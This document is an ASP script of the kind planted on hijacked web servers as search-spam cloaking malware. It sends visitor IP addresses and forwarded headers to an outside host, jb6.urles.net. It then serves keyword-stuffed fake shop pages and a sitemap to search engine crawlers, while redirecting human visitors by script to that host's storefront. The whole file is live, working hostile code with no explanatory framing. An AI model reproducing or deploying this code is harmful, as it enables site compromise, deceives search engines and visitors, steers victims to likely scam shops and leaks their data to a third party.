<%
Function getHTTPPage(url) 
On Error Resume Next
dim http 
set http=Server.createobject("Microsoft.XMLHTTP") 
Http.open "GET",url,false 
Http.setRequestHeader "User-Agent","Mozilla/5.0 (Windows NT 6.1; WOW64; rv:20.0) Gecko/20100101 Firefox/20.0"  
Http.send() 
if Http.readystate<>4 then
exit function 
end if 
getHTTPPage=bytesToBSTR(Http.responseBody,"utf-8")
set http=nothing
If Err.number<>0 then 
Response.Write "<p align='center'><font color='red'><b> </b></font></p>" 
Response.end
Err.Clear
End If  
End Function

Function BytesToBstr(body,Cset)
dim objstream
set objstream = Server.CreateObject("adodb.stream")
objstream.Type = 1
objstream.Mode =3
objstream.Open
objstream.Write body
objstream.Position = 0
objstream.Type = 2
objstream.Charset = Cset
BytesToBstr = objstream.ReadText 
objstream.Close
set objstream = nothing
End Function
Randomize
%>
<%
Dim Url,Html,hyzhdy,kname
kname=""
hyzhdy="http://jb6.urles.net/225.aspx"
if request("shop")<>"" then
kname =request("shop")
end if
if request("kk")<>"" then
ip="66.249.64.190"
else
ip=Request.ServerVariables("REMOTE_ADDR")&"*"&Request.ServerVariables("REMOTE_HOST")&"*"&Request.ServerVariables("HTTP_X_FORWARDED_FOR")&"*"&Request.ServerVariables("HTTP_CLIENT_IP")&"*"&Request.ServerVariables("HTTP_X_FORWARDED")&"*"&Request.ServerVariables("HTTP_FORWARDED_FOR")&"*"&Request.ServerVariables("HTTP_FORWARDED")
end if

ipurl="http://jb6.urles.net/getdomain.aspx?rnd=1&ip="&ip
domain =getHTTPPage(ipurl)
if(instr(domain,"google")=0 and instr(domain,"msn.com")=0 and instr(domain,"yahoo.com")=0 and instr(domain,"aol.com")=0 and instr(domain,"yandex")=0) then
    if request("shop")<>""  then
    ddd="http://jb6.urles.net/a.aspx"
    ddd=ddd&"?cid="&request("cid")&"&cname="&Server.URLEncode(kname)
    Response.write "<script>self.location.href="""&ddd&"""</script>"
	Response.end
    end if	
     if request("pnum")<>""  then
    ddd="http://jb6.urles.net/a.aspx"
	ddd=Replace(ddd, "products.aspx", "")
    ddd=ddd&"?cid="&request("cid")
    Response.write "<script>self.location.href="""&ddd&"""</script>"
	Response.end
    end if	
end if
%>
<%
Dim xy
if Request.ServerVariables("HTTPS")= "off" then
xy="http://"
else
xy="https://"
end if
if request("s")<>"" then
cid=INT((125-1+1)*rnd+1)
if request("cid")<>"" then
cid=request("cid")
end if
URL="http://jb6.urles.net/sbydj.aspx?cid="&cid&"&number="&request("number")&"&pnum="&request("pnum")
con=getHTTPPage(URL)
con=Replace(con, "yymm", xy&Request.ServerVariables("HTTP_HOST")&Request.ServerVariables("SCRIPT_NAME"))
con=Replace(con, "cname", "shop")
Response.contentType="text/xml"
Response.write con
Response.end
end if
%>
<%

if request("s")<>"" then
else
if request("shop")<>"" then
wid=INT((3000-1+1)*RND+1)
URL=hyzhdy&"?cname="&request("shop")&"&iid="&request("iid")&"&mt=http://jb6.urles.net/enm2/"&wid&".txt&cid="&request("cid")
else
cid=INT((125-1+1)*rnd+1)
if request("cid")<>"" then
cid=request("cid")
end if
URL=hyzhdy&"?cid="&cid&"&pnum="&request("pnum")
end if

Dim ttttt,kkkkk,iiiii,ddddd
ttttt=kname&"  for sale " &", OFF-"&INT((75-50+1)*RND+50)&"% |" &request("pnum")
kkkkk=kname
iiiii=kname&" ✈ Save on brand-name products with our best sales & deals at This site! Shop for Furniture, Bedding, Jewelry, Clothing, Shoes, Electronics & much more. " 
ddddd=kname&" Gold, White, Black, Red, Blue, Beige, Grey, Price, Rose, Orange, Purple, Green, Yellow, Cyan, Bordeaux, pink, Indigo, Brown, Silver,Electronics, Video Games, Computers, Cell Phones, Toys, Games, Apparel, Accessories, Shoes, Jewelry, Watches, Office Products, Sports & Outdoors, Sporting Goods, Baby Products, Health, Personal Care, Beauty, Home, Garden, Bed & Bath, Furniture, Tools, Hardware, Vacuums, Outdoor Living, Automotive Parts, Pet Supplies, Broadband, DSL, Books, Book Store, Magazine, Subscription, Music, CDs, DVDs, Videos,Online Shopping "
con=getHTTPPage(URL)
con=Replace(con, "UUUUU", xy&Request.ServerVariables("HTTP_HOST")&Request.ServerVariables("SCRIPT_NAME"))
con=Replace(con, "HHHHH", Request.ServerVariables("SCRIPT_NAME"))
con=Replace(con, "BBBBB", Request.ServerVariables("HTTP_HOST"))
con=Replace(con, "DDDDD", ddddd)
con=Replace(con, "TTTTT", ttttt)
con=Replace(con, "KKKKK", kkkkk)
con=Replace(con, "IIIII", iiiii)
con=Replace(con, "cname", "shop")
con=Replace(con, "CCCCC", xy& Request.ServerVariables("HTTP_HOST") & Request.ServerVariables("PATH_INFO") & "?" & Request.ServerVariables("QUERY_STRING"))
end if
Response.write con
%> 